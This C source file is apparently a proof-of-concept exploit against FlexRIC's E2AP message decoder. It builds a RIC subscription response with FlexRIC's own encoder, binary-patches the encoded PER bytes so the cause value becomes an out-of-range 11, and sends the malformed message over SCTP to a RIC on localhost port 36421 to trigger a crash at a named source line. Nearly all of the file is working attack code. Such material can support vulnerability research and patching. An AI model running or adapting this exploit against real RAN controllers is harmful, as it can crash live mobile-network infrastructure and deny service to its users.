/* PB1-SIM-002 v5: Crash at e2ap_msg_dec_asn.c:685
 * Uses FlexRIC's own e2ap_enc_subscription_response_asn() with ricRequest=10
 * (passes encoder assert), then binary-patches the PER to change 10->11.
 * Compile with --needs-asn.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <sys/socket.h>
#include <netinet/sctp.h>
#include <stdbool.h>
#include <stdint.h>

/* ---- Inline FlexRIC type definitions (avoid extra -I paths) ---- */

typedef struct {
  size_t len;
  uint8_t *buf;
} byte_array_t;

typedef enum {
  CAUSE_NOTHING, CAUSE_RICREQUEST, CAUSE_RICSERVICE, CAUSE_E2NODE,
  CAUSE_TRANSPORT, CAUSE_PROTOCOL, CAUSE_MISC
} cause_e;

typedef enum {
  CAUSE_RIC_RAN_FUNCTION_ID_INVALID = 0,
  CAUSE_RIC_ACTION_NOT_SUPPORTED = 1,
  CAUSE_RIC_EXCESSIVE_ACTIONS = 2,
  CAUSE_RIC_DUPLICATE_ACTION = 3,
  CAUSE_RIC_DUPLICATE_EVENT_TRIGGER = 4,
  CAUSE_RIC_FUNCTION_RESOURCE_LIMIT = 5,
  CAUSE_RIC_REQUEST_ID_UNKNOWN = 6,
  CAUSE_RIC_INCONSISTENT_ACTION_SUBSEQUENT_ACTION_SEQUENCE = 7,
  CAUSE_RIC_CONTROL_MESSAGE_INVALID = 8,
  CAUSE_RIC_CALL_PROCESS_ID_INVALID = 9,
  CAUSE_RIC_CONTROL_TIMER_EXPIRED = 10,
  CAUSE_RIC_CONTROL_FAILED_TO_EXECUTE = 11,
  CAUSE_RIC_SYSTEM_NOT_READY = 12,
  CAUSE_RIC_UNSPECIFIED = 13
} cause_RIC_e;

typedef struct {
  cause_e present;
  union {
    cause_RIC_e ricRequest;
    int ricService;
    int e2Node;
    int transport;
    int protocol;
    int misc;
  };
} cause_t;

typedef struct {
  uint32_t ric_req_id;
  uint16_t ric_inst_id;
  uint16_t ran_func_id;
} ric_gen_id_t;

typedef struct {
  uint8_t ric_act_id;
} ric_action_admitted_t;

typedef struct {
  uint8_t ric_act_id;
  cause_t cause;
} ric_action_not_admitted_t;

typedef struct {
  ric_gen_id_t ric_id;
  ric_action_admitted_t* admitted;
  size_t len_admitted;
  ric_action_not_admitted_t* not_admitted;
  size_t len_na;
} ric_subscription_response_t;

/* Declared in FlexRIC's encoder — linked from libnear_ric.a */
extern byte_array_t e2ap_enc_subscription_response_asn(
    const ric_subscription_response_t* sr);

#define E2AP_PPID 18

int main(void) {
    /* Encode with ricRequest=10 (passes encoder assert < 11) */
    ric_action_admitted_t adm = { .ric_act_id = 0 };
    ric_action_not_admitted_t nadm_10 = {
        .ric_act_id = 1,
        .cause = { .present = CAUSE_RICREQUEST,
                    .ricRequest = CAUSE_RIC_CONTROL_TIMER_EXPIRED } /* =10 */
    };
    ric_subscription_response_t sr10 = {
        .ric_id = { .ric_req_id = 1021, .ric_inst_id = 0, .ran_func_id = 2 },
        .admitted = &adm, .len_admitted = 1,
        .not_admitted = &nadm_10, .len_na = 1
    };
    byte_array_t per10 = e2ap_enc_subscription_response_asn(&sr10);
    if (!per10.buf || per10.len == 0) {
        fprintf(stderr, "Encode with ricRequest=10 FAILED\n");
        return 1;
    }
    printf("Encoded ricRequest=10: %zu bytes\n", per10.len);

    /* Encode with ricRequest=0 for comparison */
    ric_action_not_admitted_t nadm_0 = {
        .ric_act_id = 1,
        .cause = { .present = CAUSE_RICREQUEST,
                    .ricRequest = CAUSE_RIC_RAN_FUNCTION_ID_INVALID } /* =0 */
    };
    ric_subscription_response_t sr0 = {
        .ric_id = { .ric_req_id = 1021, .ric_inst_id = 0, .ran_func_id = 2 },
        .admitted = &adm, .len_admitted = 1,
        .not_admitted = &nadm_0, .len_na = 1
    };
    byte_array_t per0 = e2ap_enc_subscription_response_asn(&sr0);
    if (!per0.buf || per0.len == 0) {
        fprintf(stderr, "Encode with ricRequest=0 FAILED\n");
        return 1;
    }
    printf("Encoded ricRequest=0:  %zu bytes\n", per0.len);

    if (per10.len != per0.len) {
        fprintf(stderr, "Length mismatch: %zu vs %zu\n", per10.len, per0.len);
        return 1;
    }

    /* Find differing byte(s) — these contain the cause value */
    printf("Diff bytes:\n");
    int patch_pos = -1;
    for (size_t i = 0; i < per10.len; i++) {
        if (per10.buf[i] != per0.buf[i]) {
            printf("  [%zu] 0x%02X vs 0x%02X (XOR=0x%02X)\n",
                   i, per10.buf[i], per0.buf[i],
                   per10.buf[i] ^ per0.buf[i]);
            if (patch_pos < 0) patch_pos = (int)i;
        }
    }

    if (patch_pos < 0) {
        fprintf(stderr, "No diff found — encoding is identical?!\n");
        return 1;
    }

    /* Determine what PER encodes for ricRequest=11.
     *
     * PER encoding of Cause CHOICE:
     *   - Cause has 6 members (ricRequest..misc) → 3 bits for index
     *   - ricRequest = index 0 → 000
     *   - CauseRICrequest is ENUMERATED(0..13,...) → 1 extension bit + 4 value bits
     *   - Total: 3 + 1 + 4 = 8 bits = 1 byte (if aligned at byte boundary)
     *
     * For value 10: 000 0 1010 = 0x0A
     * For value  0: 000 0 0000 = 0x00
     * For value 11: 000 0 1011 = 0x0B
     *
     * But alignment might shift things. Use the diff to compute.
     */
    uint8_t val10_byte = per10.buf[patch_pos];
    uint8_t val0_byte = per0.buf[patch_pos];
    uint8_t diff_mask = val10_byte ^ val0_byte;

    printf("Patch position: %d\n", patch_pos);
    printf("Value for 10: 0x%02X\n", val10_byte);
    printf("Value for  0: 0x%02X\n", val0_byte);
    printf("Diff mask:    0x%02X\n", diff_mask);

    /* The cause value 10 encodes in PER as some bit pattern.
     * Value 11 = 10 + 1. In the diff mask, value 10 contributed bits
     * 1010 and value 0 contributed 0000. So:
     * val10_byte = base | (10 << shift)
     * val0_byte  = base | (0  << shift) = base
     * base = val0_byte
     * val11_byte = base | (11 << shift) = val0_byte | (11 * (val10_byte - val0_byte) / 10)
     *
     * But simpler: since the diff is exactly (10 << shift), we can compute:
     * step = (val10_byte - val0_byte) — this is (10 << shift) in the byte
     * target = val0_byte + 11 * step / 10
     *
     * Or even simpler: val11 = val10 + step/10 (one more than val10)
     */
    int step = (int)val10_byte - (int)val0_byte;
    if (step <= 0) {
        fprintf(stderr, "Unexpected diff: val10=0x%02X val0=0x%02X\n",
                val10_byte, val0_byte);
        return 1;
    }
    int unit = step / 10; /* each increment of cause value */
    if (unit * 10 != step) {
        fprintf(stderr, "Non-uniform encoding: step=%d not div by 10\n", step);
        /* Fall back: just add 1 unit to val10 (try +1 on the low nibble) */
        unit = 1;
    }
    uint8_t val11_byte = (uint8_t)(val10_byte + unit);
    printf("Computed val11_byte: 0x%02X (unit=%d)\n", val11_byte, unit);

    /* Apply the patch */
    uint8_t *patched = malloc(per10.len);
    memcpy(patched, per10.buf, per10.len);
    patched[patch_pos] = val11_byte;

    /* Hexdump patched bytes around patch point */
    printf("Patched PER around [%d]:", patch_pos);
    int start = patch_pos > 4 ? patch_pos - 4 : 0;
    int end = (int)(patch_pos + 5 < (int)per10.len ? patch_pos + 5 : per10.len);
    for (int i = start; i < end; i++)
        printf(" %02X", patched[i]);
    printf("\n");

    /* Write patched PER to file for inspection */
    FILE *fp = fopen("/tmp/pb1_002_patched.per", "wb");
    if (fp) { fwrite(patched, 1, per10.len, fp); fclose(fp); }

    printf("Sending %zu patched PER bytes...\n", per10.len);

    /* Send via SCTP */
    int fd = socket(AF_INET, SOCK_STREAM, IPPROTO_SCTP);
    if (fd < 0) { perror("socket"); free(patched); return 1; }

    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(36421);
    inet_pton(AF_INET, "127.0.0.1", &addr.sin_addr);

    if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        perror("connect"); close(fd); free(patched); return 1;
    }
    printf("Connected to RIC\n");

    int ret = sctp_sendmsg(fd, patched, per10.len, NULL, 0,
                           htonl(E2AP_PPID), 0, 0, 0, 0);
    if (ret < 0) { perror("sctp_sendmsg"); }
    else { printf("Sent %d bytes\n", ret); }

    usleep(2000000);
    close(fd);
    free(patched);
    free(per10.buf);
    free(per0.buf);
    return 0;
}
